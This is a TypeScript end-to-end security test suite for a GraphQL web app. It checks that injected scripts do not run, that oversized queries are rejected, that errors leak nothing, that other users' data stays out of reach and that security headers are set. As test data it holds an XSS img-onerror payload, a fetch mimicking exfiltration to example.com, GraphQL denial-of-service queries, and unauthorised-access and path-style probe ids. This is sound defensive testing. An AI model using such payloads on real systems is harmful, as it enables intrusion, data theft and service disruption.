import { ADMINS, ask, newPerson, register, sessionOf } from "../api.js";
import { button, expect, test } from "../fixtures.js";

const BFF_URL = process.env.BFF_URL ?? "http://localhost:5001";

const post = (body: string, headers: Record<string, string> = {}) =>
  fetch(`${BFF_URL}/graphql`, {
    method: "POST",
    headers: { "Content-Type": "application/json", ...headers },
    body,
  });
const query = (text: string) => JSON.stringify({ query: text });

test("code that gets into the page doesn't run, and can't talk to others", async ({
  page,
}) => {
  await page.goto("/login");
  await expect(button(page, "Log in")).toBeVisible();
  const { ran, sent } = await page.evaluate(async () => {
    const world = window as unknown as { ran?: boolean };
    const script = document.createElement("script");
    script.textContent = "window.ran = true";
    document.head.append(script);
    const image = document.createElement("div");
    image.innerHTML = '<img src="x" onerror="window.ran = true">';
    document.body.append(image);
    const sent = await fetch("https://example.com/?stolen=1").then(
      () => true,
      () => false
    );
    await new Promise((resolve) => setTimeout(resolve, 300));
    return { ran: !!world.ran, sent };
  });
  expect({ ran, sent }).toEqual({ ran: false, sent: false });
});

test("a request can't keep the system busy", async () => {
  const started = Date.now();
  for (const text of [
    `{ usage { credits ${"@skip(if: false) ".repeat(20_000)} } }`,
    `${"{ a ".repeat(20_000)}${"}".repeat(20_000)}`,
    `{ ${Array.from({ length: 50 }, (_, i) => `a${i}: usage { credits }`)} }`,
  ]) {
    const response = await post(query(text));
    expect(response.status).toBe(400);
    expect((await response.text()).length).toBeLessThan(5_000);
  }
  expect(Date.now() - started).toBeLessThan(3_000);
});

test("errors don't tell how the system is made", async () => {
  for (const body of [query("{ scenario_ { id } }"), "{", "[]"]) {
    const text = await (await post(body)).text();
    expect(text).not.toMatch(/Did you mean|node_modules|at .*\.js|Unexpected/);
  }
  const schema = await (
    await post(query("{ __schema { types { name } } }"))
  ).json();
  expect(schema.data).toBeFalsy();
});

test("someone else sees and changes nothing", async () => {
  const person = newPerson();
  await register(person);
  const [hers, other] = [await sessionOf(ADMINS.security), await sessionOf(person)];
  const code = "def algorithm(parameters):\n    pass\n";
  const { createAlgorithm } = await ask(
    "mutation ($input: NewAlgorithmInput!) { createAlgorithm(input: $input) { id } }",
    { input: { name: "Mine", code } },
    hers
  );
  const { createScenario } = await ask(
    'mutation { createScenario(input: { name: "Mine" }) { scenario { id } } }',
    {},
    hers
  );
  const algorithm = createAlgorithm.id;
  const scenario = createScenario.scenario.id;
  for (const text of [
    `{ algorithm(id: "${algorithm}") { name } }`,
    `{ algorithmCode(id: "${algorithm}", version: 1) { code } }`,
    `{ sharing(kind: algorithm, id: "${algorithm}") { emails } }`,
    `mutation { deleteAlgorithm(id: "${algorithm}") }`,
    `mutation { share(kind: algorithm, id: "${algorithm}", input: { visibility: public, emails: [] }) { visibility } }`,
    `{ publication(id: "${algorithm}") { status } }`,
    `mutation { askToPublish(id: "${algorithm}", paper: {}) { status } }`,
    `mutation { giveUpPublishing(id: "${algorithm}") }`,
    "{ publicationRequests { ownerEmail } }",
    `mutation { decidePublication(requestId: "${algorithm}", approved: true) { status } }`,
    `{ scenario(id: "${scenario}") { name } }`,
    `mutation { replaceScenarioFile(id: "${scenario}") { uploadUrl } }`,
    `mutation { updateScenario(id: "${scenario}", input: { name: "x" }) { id } }`,
    `mutation { deleteScenario(id: "${scenario}") }`,
    "{ people { email } }",
    "{ savedAlgorithms(scope: everyone) { id } }",
    'mutation { giveCredits(personId: "1", amount: 5) }',
    // Neighbours of an internal address
    '{ scenario(id: ".") { name } }',
    '{ run(id: "..") { id } }',
  ]) {
    await expect(ask(text, {}, other), text).rejects.toThrow(
      /not found|Only admins|restricted to administrators/
    );
    await expect(ask(text, {}), text).rejects.toThrow("Log in to continue");
  }
  const { algorithm: found } = await ask(
    `{ algorithm(id: "${algorithm}") { name visibility } }`,
    {},
    hers
  );
  expect(found).toEqual({ name: "Mine", visibility: "private" });
});

test("the login says the same with and without an account", async () => {
  const tryWith = async (email: string) => {
    const started = Date.now();
    const error = await sessionOf({
      ...ADMINS.security,
      email,
      password: "Wr0ng#one",
    }).catch(({ message }) => message);
    return { error, time: Date.now() - started };
  };
  const known = await tryWith(ADMINS.security.email);
  const unknown = await tryWith(newPerson().email);
  expect(unknown.error).toBe(known.error);
  expect(Math.abs(unknown.time - known.time)).toBeLessThan(400);
});

test("every file of the app is sent with the same protection", async ({
  request,
}) => {
  const page = await request.get("/login");
  const script = /\/_expo\/[^"]+\.js/.exec(await page.text())![0];
  const cached: Record<string, RegExp> = {
    "/login": /^no-cache$/,
    [script]: /immutable/,
  };
  for (const [path, cache] of Object.entries(cached)) {
    const headers = (await request.get(path)).headers();
    expect(headers["x-content-type-options"]).toBe("nosniff");
    expect(headers["content-security-policy"]).toContain("frame-ancestors");
    expect(headers["cache-control"]).toMatch(cache);
  }
});
